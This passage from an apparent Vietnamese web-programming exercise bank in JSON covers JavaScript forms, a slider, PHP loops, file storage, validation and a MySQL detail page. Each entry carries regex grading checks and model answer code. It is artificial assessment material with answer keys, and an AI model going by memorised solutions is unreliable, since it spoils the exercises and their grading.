   "source": "Lab 02, phần 2 bài 2; đề HK191 câu 3 (2 điểm)",
   "prompt": "Viết `bai3.html` và `script.js` (mã JavaScript phải nằm trong tệp riêng):\n1. Hai ô nhập số a, b; hộp chọn phép tính: + − × ÷ và lũy thừa.\n2. Nút \"Tính\": hiện kết quả dạng `2 + 4 = 6`.\n3. Nút \"Xoá\": trả form về ban đầu và xóa kết quả.\n4. Dữ liệu trống hoặc không phải số, hoặc chia cho 0: hiện `alert(\"Lỗi dữ liệu\")`.",
   "checks": [
    {
     "t": "Nhúng tệp bằng `<script src>`",
     "r": "<script[^>]+src="
    },
    {
     "t": "Hộp chọn `<select>`",
     "r": "<select"
    },
    {
     "t": "Đọc giá trị bằng `.value`",
     "r": "\\.value"
    },
    {
     "t": "Đổi sang số",
     "r": "Number\\(|parseFloat\\(|\\+\\s*document"
    },
    {
     "t": "Kiểm tra số bằng `isNaN`",
     "r": "isNaN"
    },
    {
     "t": "Kiểm tra rỗng",
     "r": "===?\\s*[\"']{2}|trim\\(\\)"
    },
    {
     "t": "Xử lý chia cho 0",
     "r": "==\\s*0|===\\s*0|isFinite"
    },
    {
     "t": "Thông báo `alert(\"Lỗi dữ liệu\")`",
     "r": "alert\\(\\s*[\"']Lỗi dữ liệu"
    },
    {
     "t": "Nút xóa dữ liệu",
     "r": "type=[\"']reset[\"']|\\.reset\\(\\)"
    }
   ],
   "files": [
    {
     "name": "bai3.html",
     "code": "<!DOCTYPE html>\n<html lang=\"vi\">\n<head>\n  <meta charset=\"UTF-8\">\n  <title>Phép tính</title>\n</head>\n<body>\n  <h2>Phép tính</h2>\n  <form id=\"f\">\n    <p>Nhập số a: <input type=\"text\" id=\"a\"></p>\n    <p>Nhập số b: <input type=\"text\" id=\"b\"></p>\n    <p>Chọn phép tính:\n      <select id=\"pt\">\n        <option value=\"+\">+</option>\n        <option value=\"-\">-</option>\n        <option value=\"*\">*</option>\n        <option value=\"/\">/</option>\n        <option value=\"^\">^</option>\n      </select>\n    </p>\n    <p><b>Kết quả:</b> <span id=\"kq\"></span></p>\n    <button type=\"button\" onclick=\"tinh()\">Tính</button>\n    <button type=\"reset\" onclick=\"xoa()\">Xoá</button>\n  </form>\n  <script src=\"script.js\"></script>\n</body>\n</html>"
    },
    {
     "name": "script.js",
     "code": "function tinh() {\n  var sa = document.getElementById(\"a\").value.trim();\n  var sb = document.getElementById(\"b\").value.trim();\n  var pt = document.getElementById(\"pt\").value;\n  document.getElementById(\"kq\").textContent = \"\";\n\n  if (sa === \"\" || sb === \"\" || isNaN(sa) || isNaN(sb)) {\n    alert(\"Lỗi dữ liệu\");\n    return;\n  }\n  var a = Number(sa), b = Number(sb), kq;\n  switch (pt) {\n    case \"+\": kq = a + b; break;\n    case \"-\": kq = a - b; break;\n    case \"*\": kq = a * b; break;\n    case \"/\":\n      if (b === 0) { alert(\"Lỗi dữ liệu\"); return; }\n      kq = a / b;\n      break;\n    case \"^\": kq = Math.pow(a, b); break;\n  }\n  document.getElementById(\"kq\").textContent = a + \" \" + pt + \" \" + b + \" = \" + kq;\n}\n\nfunction xoa() {\n  document.getElementById(\"kq\").textContent = \"\";\n}"
    }
   ],
   "expect": "",
   "why": "**Ba lỗi mất điểm nhiều nhất:**\n1. Không đổi sang số nên `2 + 4` ra `24`.\n2. Quên kiểm tra rỗng, vì `isNaN(\"\")` là `false`.\n3. Quên `break` trong `switch`.\nNút \"Tính\" phải là `type=\"button\"`; nếu để mặc định là submit thì trang tải lại và mất kết quả.",
   "lang": [
    "JavaScript"
   ]
  },
  {
   "id": "register-js",
   "group": "Lab 02 – Responsive, JavaScript, DOM",
   "lo": "L.O.1.2",
   "kind": "web",
   "title": "Form đăng ký, kiểm tra bằng JavaScript",
   "source": "Lab 02, phần 2 bài 3",
   "prompt": "Viết form đăng ký gồm: First name, Last name, Email, Password, Gender (radio), Country (select), About (textarea), ô đồng ý điều khoản, nút Submit và Reset.\nKiểm tra bằng JavaScript, **không** dùng validator có sẵn của HTML5:\n1. First name, Last name, Password: 2–30 ký tự.\n2. Email dạng `<sth>@<sth>.<sth>`.\n3. Phải chọn Gender. About tối đa 10000 ký tự. Phải tick đồng ý.\n4. Có lỗi thì hiện lỗi, đúng hết thì hiện \"Complete!\".\n(Lab còn yêu cầu Birthday bằng 3 hộp chọn, bạn tự thêm nếu muốn.)",
   "checks": [
    {
     "t": "Chặn gửi form bằng `preventDefault` hoặc `return false`",
     "r": "preventDefault|return false"
    },
    {
     "t": "Kiểm tra độ dài 2–30",
     "r": "length\\s*<\\s*2[\\s\\S]*30"
    },
    {
     "t": "Kiểm tra email bằng biểu thức chính quy",
     "r": "@[\\s\\S]{0,20}\\\\\\."
    },
    {
     "t": "Kiểm tra radio bằng `:checked`",
     "r": "checked"
    },
    {
     "t": "Kiểm tra checkbox điều khoản",
     "r": "\\.checked"
    },
    {
     "t": "About tối đa 10000",
     "r": "10000"
    },
    {
     "t": "Hiện \"Complete!\"",
     "r": "Complete!"
    },
    {
     "t": "Có textarea và select",
     "r": "<textarea[\\s\\S]*|<select[\\s\\S]*"
    }
   ],
   "files": [
    {
     "name": "index.html",
     "code": "<!DOCTYPE html>\n<html lang=\"vi\">\n<head>\n  <meta charset=\"UTF-8\">\n  <title>Đăng ký</title>\n</head>\n<body>\n  <form id=\"f\" novalidate>\n    <p>First name: <input type=\"text\" name=\"first\"></p>\n    <p>Last name: <input type=\"text\" name=\"last\"></p>\n    <p>Email: <input type=\"text\" name=\"email\"></p>\n    <p>Password: <input type=\"password\" name=\"pw\"></p>\n    <p>Gender:\n      <label><input type=\"radio\" name=\"gender\" value=\"nam\"> Nam</label>\n      <label><input type=\"radio\" name=\"gender\" value=\"nu\"> Nữ</label>\n      <label><input type=\"radio\" name=\"gender\" value=\"khac\"> Không xác định</label>\n    </p>\n    <p>Country:\n      <select name=\"country\">\n        <option>Vietnam</option><option>Australia</option>\n        <option>United States</option><option>India</option><option>Other</option>\n      </select>\n    </p>\n    <p>About:<br><textarea name=\"about\" rows=\"3\" cols=\"30\"></textarea></p>\n    <p><label><input type=\"checkbox\" name=\"agree\"> Tôi đồng ý với điều khoản</label></p>\n    <button type=\"submit\">Submit</button>\n    <button type=\"reset\">Reset</button>\n  </form>\n  <p id=\"msg\"></p>\n  <script src=\"script.js\"></script>\n</body>\n</html>"
    },
    {
     "name": "script.js",
     "code": "var f = document.getElementById(\"f\");\n\nfunction saiDoDai(s) {\n  return s.length < 2 || s.length > 30;\n}\n\nf.addEventListener(\"submit\", function (e) {\n  e.preventDefault();\n  var loi = [];\n  if (saiDoDai(f.first.value.trim())) loi.push(\"First name phải từ 2-30 ký tự\");\n  if (saiDoDai(f.last.value.trim())) loi.push(\"Last name phải từ 2-30 ký tự\");\n  if (!/^[^\\s@]+@[^\\s@]+\\.[^\\s@]+$/.test(f.email.value)) loi.push(\"Email sai định dạng\");\n  if (saiDoDai(f.pw.value)) loi.push(\"Password phải từ 2-30 ký tự\");\n  if (!document.querySelector('input[name=\"gender\"]:checked')) loi.push(\"Chưa chọn giới tính\");\n  if (f.about.value.length > 10000) loi.push(\"About tối đa 10000 ký tự\");\n  if (!f.agree.checked) loi.push(\"Bạn chưa đồng ý điều khoản\");\n\n  var msg = document.getElementById(\"msg\");\n  if (loi.length > 0) {\n    msg.style.color = \"red\";\n    msg.innerText = loi.join(\"\\n\");\n  } else {\n    msg.style.color = \"green\";\n    msg.innerText = \"Complete!\";\n  }\n});"
    }
   ],
   "expect": "",
   "why": "• `f.first` lấy ô có `name=\"first\"` trong form, viết gọn hơn `getElementById`.\n• Gom lỗi vào mảng để hiện **tất cả** lỗi một lần.\n• `novalidate` tắt kiểm tra có sẵn của HTML5, đúng yêu cầu Lab.",
   "lang": [
    "HTML",
    "JavaScript"
   ]
  },
  {
   "id": "carousel",
   "group": "Lab 02 – Responsive, JavaScript, DOM",
   "lo": "L.O.1.2",
   "kind": "web",
   "title": "Slider ảnh tự chuyển",
   "source": "Lab 02, phần 2 bài 4 (tự viết, không dùng thư viện)",
   "prompt": "Viết một slider đơn giản có 3 \"ảnh\" (dùng `<div>` có màu và chữ khác nhau):\n1. Mỗi lúc chỉ hiện một ảnh.\n2. Nút Trước/Sau chuyển vòng quanh.\n3. Tự chuyển sau mỗi 3 giây.\n4. Rộng 100% khung chứa.",
   "checks": [
    {
     "t": "Biến lưu vị trí hiện tại",
     "r": "(var|let)\\s+\\w+\\s*=\\s*0"
    },
    {
     "t": "Chuyển vòng bằng phép chia dư `%`",
     "r": "%"
    },
    {
     "t": "Tự chạy bằng `setInterval`",
     "r": "setInterval"
    },
    {
     "t": "Ẩn/hiện bằng `display` hoặc class",
     "r": "display|classList"
    },
    {
     "t": "Nút Trước và Sau",
     "r": "(<button[\\s\\S]*){2}"
    }
   ],
   "files": [
    {
     "name": "index.html",
     "code": "<!DOCTYPE html>\n<html lang=\"vi\">\n<head>\n  <meta charset=\"UTF-8\">\n  <title>Slider</title>\n  <style>\n    .slide { display: none; width: 100%; height: 160px; line-height: 160px; text-align: center; color: white; }\n    .slide.hien { display: block; }\n  </style>\n</head>\n<body>\n  <div class=\"slide\" style=\"background: teal\">Ảnh 1</div>\n  <div class=\"slide\" style=\"background: maroon\">Ảnh 2</div>\n  <div class=\"slide\" style=\"background: navy\">Ảnh 3</div>\n  <button onclick=\"chuyen(-1)\">Trước</button>\n  <button onclick=\"chuyen(1)\">Sau</button>\n  <script src=\"script.js\"></script>\n</body>\n</html>"
    },
    {
     "name": "script.js",
     "code": "var slides = document.getElementsByClassName(\"slide\");\nvar i = 0;\n\nfunction hien() {\n  for (var k = 0; k < slides.length; k++) slides[k].classList.remove(\"hien\");\n  slides[i].classList.add(\"hien\");\n}\n\nfunction chuyen(buoc) {\n  i = (i + buoc + slides.length) % slides.length;\n  hien();\n}\n\nhien();\nsetInterval(function () { chuyen(1); }, 3000);"
    }
   ],
   "expect": "",
   "why": "`(i + buoc + n) % n` giúp đi vòng: cộng thêm `n` để khi lùi từ 0 không ra số âm.",
   "lang": [
    "CSS",
    "JavaScript"
   ]
  },
  {
   "id": "php-expr",
   "group": "Lab 03 – PHP, MySQL, AJAX",
   "lo": "L.O.2.1",
   "kind": "php",
   "title": "In biểu thức và kết quả",
   "source": "Lab 03, phần 1 bài 1",
   "prompt": "Cho `$x = 10; $y = 7;`. Viết PHP in ra đúng các dòng sau. Chỉ dùng biến, không viết số trong lệnh `echo`.",
   "checks": [
    {
     "t": "Khai báo `$x` và `$y`",
     "r": "\\$x\\s*=\\s*10[\\s\\S]*\\$y\\s*=\\s*7"
    },
    {
     "t": "Phép tính nằm ngoài chuỗi, nối bằng dấu chấm",
     "r": "[\"']\\s*\\.\\s*\\(?\\s*\\$x\\s*[+\\-*/%]\\s*\\$y"
    },
    {
     "t": "Đủ 5 phép tính",
     "r": "\\+[\\s\\S]*-[\\s\\S]*\\*[\\s\\S]*/[\\s\\S]*%"
    },
    {
     "t": "Xuống dòng bằng `<br>`",
     "r": "<br"
    }
   ],
   "files": [
    {
     "name": "index.php",
     "code": "<?php\n$x = 10;\n$y = 7;\necho \"$x + $y = \" . ($x + $y) . \"<br>\";\necho \"$x - $y = \" . ($x - $y) . \"<br>\";\necho \"$x * $y = \" . ($x * $y) . \"<br>\";\necho \"$x / $y = \" . ($x / $y) . \"<br>\";\necho \"$x % $y = \" . ($x % $y) . \"<br>\";\n?>"
    }
   ],
   "expect": "10 + 7 = 17\n10 - 7 = 3\n10 * 7 = 70\n10 / 7 = 1.4285714285714\n10 % 7 = 3",
   "why": "Phải có **ngoặc tròn** quanh phép tính. Biến trong nháy kép được thay giá trị, nhưng phép tính trong chuỗi thì không chạy.",
   "lang": [
    "PHP"
   ]
  },
  {
   "id": "php-switch",
   "group": "Lab 03 – PHP, MySQL, AJAX",
   "lo": "L.O.2.1",
   "kind": "php",
   "title": "Hàm thông điệp với switch",
   "source": "Lab 03, phần 1 bài 2",
   "prompt": "Viết hàm PHP nhận một số nguyên dương, in thông điệp theo phần dư khi chia cho 5, dùng `switch`:\n0: Hello; 1: How are you?; 2: I'm doing well, thank you; 3: See you later; 4: Good-bye.\nGọi thử hàm với số 7.",
   "checks": [
    {
     "t": "Định nghĩa hàm có tham số",
     "r": "function\\s+\\w+\\s*\\(\\s*\\$\\w+"
    },
    {
     "t": "`switch` với phép chia dư",
     "r": "switch\\s*\\(\\s*\\$\\w+\\s*%\\s*5"
    },
    {
     "t": "Đủ 5 `case`",
     "r": "(case\\s+\\d[\\s\\S]*){5}"
    },
    {
     "t": "Có `break`",
     "r": "break\\s*;"
    },
    {
     "t": "Xử lý dấu nháy trong `I'm`",
     "r": "\"I'm|I\\\\'m"
    },
    {
     "t": "Có gọi hàm",
     "r": "\\w+\\(\\s*7\\s*\\)"
    }
   ],
   "files": [
    {
     "name": "index.php",
     "code": "<?php\nfunction thongDiep($n) {\n    switch ($n % 5) {\n        case 0: echo \"Hello\"; break;\n        case 1: echo \"How are you?\"; break;\n        case 2: echo \"I'm doing well, thank you\"; break;\n        case 3: echo \"See you later\"; break;\n        case 4: echo \"Good-bye\"; break;\n    }\n}\nthongDiep(7);\n?>"
    }
   ],
   "expect": "I'm doing well, thank you\n(vì 7 chia 5 dư 2)",
   "why": "Chuỗi có `I'm` nên bọc bằng nháy kép, hoặc viết `'I\\'m ...'`. Quên `break` sẽ in dồn các case sau.",
   "lang": [
    "PHP"
   ]
  },
  {
   "id": "php-loops",
   "group": "Lab 03 – PHP, MySQL, AJAX",
   "lo": "L.O.2.1",
   "kind": "php",
   "title": "Số lẻ và bảng nhân 7×7",
   "source": "Lab 03, phần 1 bài 3–4",
   "prompt": "Viết PHP:\n1. In các số lẻ từ 0 đến 100 bằng vòng lặp `for`.\n2. In lại bằng vòng lặp `while`.\n3. In bảng nhân 7×7 trong một `<table>` có viền, dùng hai vòng lặp lồng nhau.",
   "checks": [
    {
     "t": "Vòng `for` cho số lẻ",
     "r": "for\\s*\\([^)]*(\\+=\\s*2|<=?\\s*\\d+)"
    },
    {
     "t": "Vòng `while`",
     "r": "while\\s*\\("
    },
    {
     "t": "Tăng biến trong `while`",
     "r": "\\+=\\s*2|\\+\\+"
    },
    {
     "t": "Mở và đóng `<table>`",
     "r": "<table[\\s\\S]*</table>"
    },
    {
     "t": "`<tr>` ở vòng ngoài, `<td>` ở vòng trong",
     "r": "<tr>[\\s\\S]*<td>[\\s\\S]*</tr>"
    },
    {
     "t": "Tích của hai biến đếm",
     "r": "\\$\\w+\\s*\\*\\s*\\$\\w+"
    }
   ],
   "files": [
    {
     "name": "index.php",
     "code": "<?php\nfor ($i = 1; $i <= 100; $i += 2) {\n    echo $i . \" \";\n}\necho \"<br>\";\n\n$i = 1;\nwhile ($i <= 100) {\n    echo $i . \" \";\n    $i += 2;\n}\n\necho \"<table border='1'>\";\nfor ($i = 1; $i <= 7; $i++) {\n    echo \"<tr>\";\n    for ($j = 1; $j <= 7; $j++) {\n        echo \"<td>\" . ($i * $j) . \"</td>\";\n    }\n    echo \"</tr>\";\n}\necho \"</table>\";\n?>"
    }
   ],
   "expect": "1 3 5 7 ... 97 99 (in 2 lần), sau đó là bảng 7 hàng, 7 cột:\nhàng 1: 1 2 3 4 5 6 7\nhàng 2: 2 4 6 8 10 12 14\n...\nhàng 7: 7 14 21 28 35 42 49",
   "why": "Trong chuỗi nháy kép, dùng nháy đơn cho thuộc tính HTML: `border='1'`. Nhớ gán lại `$i = 1` trước vòng `while`.",
   "lang": [
    "PHP"
   ]
  },
  {
   "id": "php-tasks-file",
   "group": "Lab 03 – PHP, MySQL, AJAX",
   "lo": "L.O.2.1",
   "kind": "php",
   "title": "To-Do List lưu vào tệp",
   "source": "Lab 03, phần 1 bài 5",
   "prompt": "Viết `index.php` quản lý công việc, lưu trong `tasks.txt`, mỗi dòng một công việc:\n1. Tệp chưa có thì tạo tệp rỗng. Đọc tệp thành mảng.\n2. Form POST thêm công việc; bỏ qua nội dung rỗng.\n3. Mỗi công việc có liên kết xóa `?action=delete&id=X`.\n4. Ghi lại vào tệp sau khi thêm hoặc xóa.",
   "checks": [
    {
     "t": "`file_exists`",
     "r": "file_exists"
    },
    {
     "t": "`file_get_contents` hoặc `file()`",
     "r": "file_get_contents|file\\("
    },
    {
     "t": "`explode(\"\\n\", ...)`",
     "r": "explode|file\\("
    },
    {
     "t": "`isset` và kiểm tra rỗng",
     "r": "isset|empty"
    },
    {
     "t": "`trim`",
     "r": "trim\\("
    },
    {
     "t": "Xóa bằng `array_splice` hoặc `unset`",
     "r": "array_splice|unset"
    },
    {
     "t": "`is_numeric` cho id",
     "r": "is_numeric|\\(int\\)"
    },
    {
     "t": "`implode` và `file_put_contents`",
     "r": "implode[\\s\\S]*|file_put_contents"
    },
    {
     "t": "`htmlspecialchars` khi in ra",
     "r": "htmlspecialchars"
    },
    {
     "t": "Chuyển hướng sau khi xử lý",
     "r": "header\\(\\s*[\"']Location"
    }
   ],
   "files": [
    {
     "name": "index.php",
     "code": "<?php\n$file = \"tasks.txt\";\nif (!file_exists($file)) {\n    file_put_contents($file, \"\");\n}\n$data = trim(file_get_contents($file));\n$tasks = $data === \"\" ? array() : explode(\"\\n\", $data);\n\nif ($_SERVER[\"REQUEST_METHOD\"] == \"POST\") {\n    $new = str_replace(array(\"\\r\", \"\\n\"), \" \", trim($_POST[\"new_task\"] ?? \"\"));\n    if ($new !== \"\") {\n        array_push($tasks, $new);\n        file_put_contents($file, implode(\"\\n\", $tasks));\n    }\n    header(\"Location: index.php\");\n    exit;\n}\n\nif (isset($_GET[\"action\"], $_GET[\"id\"]) && $_GET[\"action\"] == \"delete\" && is_numeric($_GET[\"id\"])) {\n    $id = (int)$_GET[\"id\"];\n    if (isset($tasks[$id])) {\n        array_splice($tasks, $id, 1);\n        file_put_contents($file, implode(\"\\n\", $tasks));\n    }\n    header(\"Location: index.php\");\n    exit;\n}\n?>\n<!DOCTYPE html>\n<html lang=\"vi\">\n<head><meta charset=\"UTF-8\"><title>Công việc</title></head>\n<body>\n  <form method=\"post\">\n    <input type=\"text\" name=\"new_task\">\n    <button type=\"submit\">Thêm</button>\n  </form>\n  <ul>\n    <?php foreach ($tasks as $id => $t): ?>\n      <li>\n        <?= htmlspecialchars($t) ?>\n        <a href=\"?action=delete&amp;id=<?= $id ?>\">Xóa</a>\n      </li>\n    <?php endforeach; ?>\n  </ul>\n</body>\n</html>"
    }
   ],
   "expect": "Thêm \"Học PHP\" và \"Làm lab\" thì `tasks.txt` có 2 dòng, trang hiện 2 mục kèm liên kết Xóa. Bấm Xóa ở mục đầu thì còn \"Làm lab\".",
   "why": "1. `explode` trên chuỗi rỗng trả về mảng có **một phần tử rỗng**, nên phải kiểm tra trước.\n2. `array_splice` đánh lại chỉ số, nên `id` trên trang luôn khớp với mảng.\n3. Chuyển hướng sau POST để F5 không thêm trùng.\n4. Lab gợi ý `htmlspecialchars` khi lưu; tốt hơn là lưu nguyên văn và mã hóa **khi in ra**.",
   "lang": [
    "PHP"
   ]
  },
  {
   "id": "calc-php",
   "group": "Lab 03 – PHP, MySQL, AJAX",
   "lo": "L.O.2.2",
   "kind": "php",
   "title": "Máy tính bằng PHP",
   "source": "Lab 03, phần 1 bài 6",
   "prompt": "Viết một tệp `calc.php` vừa hiện form, vừa tính. Hỗ trợ cộng, trừ, nhân, chia, lũy thừa, nghịch đảo (1/a).\nDữ liệu không phải số hoặc chia cho 0 thì hiện \"Lỗi dữ liệu\". Sau khi gửi, các ô giữ lại giá trị đã nhập.",
   "checks": [
    {
     "t": "Form POST về chính trang",
     "r": "method=[\"']post[\"']"
    },
    {
     "t": "Kiểm tra request là POST",
     "r": "REQUEST_METHOD|isset\\(\\s*\\$_POST"
    },
    {
     "t": "`is_numeric`",
     "r": "is_numeric"
    },
    {
     "t": "`switch` hoặc `if` theo phép tính",
     "r": "switch|elseif|else if|match"
    },
    {
     "t": "Kiểm tra chia cho 0",
     "r": "==\\s*0|!=\\s*0"
    },
    {
     "t": "Lũy thừa bằng `pow` hoặc `**`",
     "r": "pow\\(|\\*\\*"
    },
    {
     "t": "Giữ giá trị bằng `value` và `htmlspecialchars`",
     "r": "value=[\\s\\S]*htmlspecialchars"
    }
   ],
   "files": [
    {
     "name": "calc.php",
     "code": "<?php\n$a = $_POST[\"a\"] ?? \"\";\n$b = $_POST[\"b\"] ?? \"\";\n$pt = $_POST[\"pt\"] ?? \"+\";\n$kq = \"\";\n\nif ($_SERVER[\"REQUEST_METHOD\"] == \"POST\") {\n    if (!is_numeric($a) || ($pt != \"inv\" && !is_numeric($b))) {\n        $kq = \"Lỗi dữ liệu\";\n    } elseif (($pt == \"/\" && $b == 0) || ($pt == \"inv\" && $a == 0)) {\n        $kq = \"Lỗi dữ liệu\";\n    } else {\n        switch ($pt) {\n            case \"+\": $r = $a + $b; break;\n            case \"-\": $r = $a - $b; break;\n            case \"*\": $r = $a * $b; break;\n            case \"/\": $r = $a / $b; break;\n            case \"^\": $r = pow($a, $b); break;\n            case \"inv\": $r = 1 / $a; break;\n            default: $r = null;\n        }\n        $kq = $r === null ? \"Lỗi dữ liệu\" : \"Kết quả: $r\";\n    }\n}\n$dsPhep = array(\"+\" => \"Cộng\", \"-\" => \"Trừ\", \"*\" => \"Nhân\", \"/\" => \"Chia\", \"^\" => \"Lũy thừa\", \"inv\" => \"Nghịch đảo của a\");\n?>\n<!DOCTYPE html>\n<html lang=\"vi\">\n<head><meta charset=\"UTF-8\"><title>Máy tính</title></head>\n<body>\n  <form method=\"post\">\n    a: <input type=\"text\" name=\"a\" value=\"<?= htmlspecialchars($a) ?>\">\n    <select name=\"pt\">\n      <?php foreach ($dsPhep as $k => $ten): ?>\n        <option value=\"<?= $k ?>\" <?= $k == $pt ? \"selected\" : \"\" ?>><?= $ten ?></option>\n      <?php endforeach; ?>\n    </select>\n    b: <input type=\"text\" name=\"b\" value=\"<?= htmlspecialchars($b) ?>\">\n    <button type=\"submit\">Tính</button>\n  </form>\n  <p><?= $kq ?></p>\n</body>\n</html>"
    }
   ],
   "expect": "a = 2, b = 8, phép lũy thừa → Kết quả: 256\na = 5, b = 0, phép chia → Lỗi dữ liệu\na = 4, nghịch đảo → Kết quả: 0.25 (không cần b)",
   "why": "`$_POST[\"a\"] ?? \"\"` nghĩa là: có thì lấy, không có thì dùng chuỗi rỗng. Nhờ vậy lần mở đầu không bị warning.\nTrong PHP 8, chia cho 0 làm dừng script, nên phải kiểm tra trước.",
   "lang": [
    "PHP"
   ]
  },
  {
   "id": "register-php",
   "group": "Lab 03 – PHP, MySQL, AJAX",
   "lo": "L.O.2.2",
   "kind": "php",
   "title": "Kiểm tra form đăng ký bằng PHP",
   "source": "Lab 03, phần 1 bài 7",
   "prompt": "Viết `register.php` hiện form và kiểm tra dữ liệu ở server:\n1. First name, Last name, Password: 2–30 ký tự.\n2. Email đúng định dạng.\n3. Ngày sinh gồm 3 ô day, month, year phải là ngày có thật.\n4. Gender là một trong: nam, nu, khac. About tối đa 10000 ký tự.\nCó lỗi thì liệt kê các lỗi, đúng hết thì in \"Complete!\".\nForm chỉ cần viết phần chính.",
   "checks": [
    {
     "t": "Chỉ xử lý khi POST",
     "r": "REQUEST_METHOD|isset\\(\\s*\\$_POST"
    },
    {
     "t": "Độ dài 2–30",
     "r": "strlen[\\s\\S]*2[\\s\\S]*30"
    },
    {
     "t": "`filter_var` với `FILTER_VALIDATE_EMAIL` hoặc `preg_match`",
     "r": "FILTER_VALIDATE_EMAIL|preg_match"
    },
    {
     "t": "Ngày hợp lệ bằng `checkdate`",
     "r": "checkdate"
    },
    {
     "t": "Whitelist giới tính bằng `in_array`",
     "r": "in_array|==\\s*[\"']nam"
    },
    {
     "t": "About tối đa 10000",
     "r": "10000"
    },
    {
     "t": "In \"Complete!\"",
     "r": "Complete!"
    }
   ],
   "files": [
    {
     "name": "register.php",
     "code": "<?php\n$loi = array();\n$xong = false;\n\nfunction saiDoDai($s) {\n    return mb_strlen($s) < 2 || mb_strlen($s) > 30;\n}\n\nif ($_SERVER[\"REQUEST_METHOD\"] == \"POST\") {\n    $first = trim($_POST[\"first\"] ?? \"\");\n    $last  = trim($_POST[\"last\"] ?? \"\");\n    $email = trim($_POST[\"email\"] ?? \"\");\n    $pw    = $_POST[\"pw\"] ?? \"\";\n    $d = (int)($_POST[\"day\"] ?? 0);\n    $m = (int)($_POST[\"month\"] ?? 0);\n    $y = (int)($_POST[\"year\"] ?? 0);\n\n    if (saiDoDai($first)) $loi[] = \"First name phải từ 2-30 ký tự\";\n    if (saiDoDai($last))  $loi[] = \"Last name phải từ 2-30 ký tự\";\n    if (!filter_var($email, FILTER_VALIDATE_EMAIL)) $loi[] = \"Email không hợp lệ\";\n    if (saiDoDai($pw)) $loi[] = \"Password phải từ 2-30 ký tự\";\n    if (!checkdate($m, $d, $y)) $loi[] = \"Ngày sinh không hợp lệ\";\n    if (!in_array($_POST[\"gender\"] ?? \"\", array(\"nam\", \"nu\", \"khac\"))) $loi[] = \"Chưa chọn giới tính\";\n    if (mb_strlen($_POST[\"about\"] ?? \"\") > 10000) $loi[] = \"About tối đa 10000 ký tự\";\n\n    $xong = count($loi) == 0;\n}\n?>\n<!DOCTYPE html>\n<html lang=\"vi\">\n<head><meta charset=\"UTF-8\"><title>Đăng ký</title></head>\n<body>\n  <?php if ($xong): ?>\n    <p>Complete!</p>\n  <?php endif; ?>\n  <?php foreach ($loi as $l): ?>\n    <p style=\"color:red\"><?= $l ?></p>\n  <?php endforeach; ?>\n\n  <form method=\"post\">\n    <p>First name: <input type=\"text\" name=\"first\"></p>\n    <p>Last name: <input type=\"text\" name=\"last\"></p>\n    <p>Email: <input type=\"text\" name=\"email\"></p>\n    <p>Password: <input type=\"password\" name=\"pw\"></p>\n    <p>Ngày sinh:\n      <select name=\"day\"><?php for ($i = 1; $i <= 31; $i++) echo \"<option>$i</option>\"; ?></select>\n      <select name=\"month\"><?php for ($i = 1; $i <= 12; $i++) echo \"<option>$i</option>\"; ?></select>\n      <select name=\"year\"><?php for ($i = 1980; $i <= 2020; $i++) echo \"<option>$i</option>\"; ?></select>\n    </p>\n    <p>\n      <input type=\"radio\" name=\"gender\" value=\"nam\"> Nam\n      <input type=\"radio\" name=\"gender\" value=\"nu\"> Nữ\n      <input type=\"radio\" name=\"gender\" value=\"khac\"> Không xác định\n    </p>\n    <p><textarea name=\"about\"></textarea></p>\n    <button type=\"submit\">Submit</button>\n    <button type=\"reset\">Reset</button>\n  </form>\n</body>\n</html>"
    }
   ],
   "expect": "Để trống tất cả → hiện danh sách lỗi.\nNgày 31/2/2005 → lỗi \"Ngày sinh không hợp lệ\".\nĐúng hết → Complete!",
   "why": "• `$loi[] = \"...\"` thêm một phần tử vào cuối mảng.\n• Thứ tự của `checkdate` là **tháng, ngày, năm**.\n• Dùng vòng lặp để in các `<option>` thay vì gõ tay 31 dòng.",
   "lang": [
    "PHP"
   ]
  },
  {
   "id": "db-detail",
   "group": "Lab 03 – PHP, MySQL, AJAX",
   "lo": "L.O.3.3",
   "kind": "php",
   "title": "Trang chi tiết sản phẩm theo id",
   "source": "Lab 03, phần 2 bài 2",
   "prompt": "Viết `detail.php` nhận `id` từ URL (`detail.php?id=5`), lấy sản phẩm bằng **prepared statement** và hiện tên, giá, mô tả, ảnh. Không tìm thấy thì trả mã 404 và báo \"Không tìm thấy sản phẩm\".",
   "checks": [
    {
     "t": "Đọc id từ `$_GET`",
     "r": "\\$_GET\\s*\\[\\s*[\"']id"
    },
    {
     "t": "Ép kiểu hoặc kiểm tra id",
     "r": "\\(int\\)|is_numeric|intval|FILTER_VALIDATE_INT"
    },
    {
     "t": "`prepare` với dấu `?`",
     "r": "prepare\\([\\s\\S]*\\?"
    },
    {
     "t": "`bind_param(\"i\", ...)`",
     "r": "bind_param\\(\\s*[\"']i[\"']|execute\\(\\s*\\["
    },
    {
     "t": "Lấy một dòng",
     "r": "fetch_assoc|->fetch\\("
    },
    {
     "t": "Xử lý không tìm thấy",
     "r": "404|Không tìm thấy"
    },
    {
     "t": "`htmlspecialchars`",
     "r": "htmlspecialchars"
    }
   ],
   "files": [
    {
     "name": "detail.php",
     "code": "<?php\n$conn = mysqli_connect(\"localhost\", \"root\", \"\", \"shop\");\nif (!$conn) die(\"Lỗi kết nối: \" . mysqli_connect_error());\nmysqli_set_charset($conn, \"utf8mb4\");\n\n$id = (int)($_GET[\"id\"] ?? 0);\n$st = $conn->prepare(\"SELECT * FROM products WHERE id = ?\");\n$st->bind_param(\"i\", $id);\n$st->execute();\n$p = $st->get_result()->fetch_assoc();\n\nif (!$p) {\n    http_response_code(404);\n    die(\"Không tìm thấy sản phẩm\");\n}\n?>\n<!DOCTYPE html>\n<html lang=\"vi\">\n<head><meta charset=\"UTF-8\"><title><?= htmlspecialchars($p[\"name\"]) ?></title></head>\n<body>\n  <h1><?= htmlspecialchars($p[\"name\"]) ?></h1>\n  <img src=\"<?= htmlspecialchars($p[\"image\"]) ?>\" alt=\"<?= htmlspecialchars($p[\"name\"]) ?>\">\n  <p>Giá: <?= number_format($p[\"price\"]) ?> đ</p>\n  <p><?= nl2br(htmlspecialchars($p[\"description\"])) ?></p>\n  <a href=\"list.php\">Quay lại</a>\n</body>\n</html>"
    }
   ],
   "expect": "`detail.php?id=5` → thông tin sản phẩm 5.\n`detail.php?id=abc` → Không tìm thấy sản phẩm.",
   "why": "Chỉ lấy một dòng nên dùng `fetch_assoc()` một lần, không cần vòng lặp.\n`(int)\"abc\"` = 0, không có sản phẩm nào có id 0, nên đi vào nhánh 404.",
   "lang": [
    "PHP"
   ]
  },
  {
   "id": "db-search-page",
   "group": "Lab 03 – PHP, MySQL, AJAX",
   "lo": "L.O.3.3",
   "kind": "php",
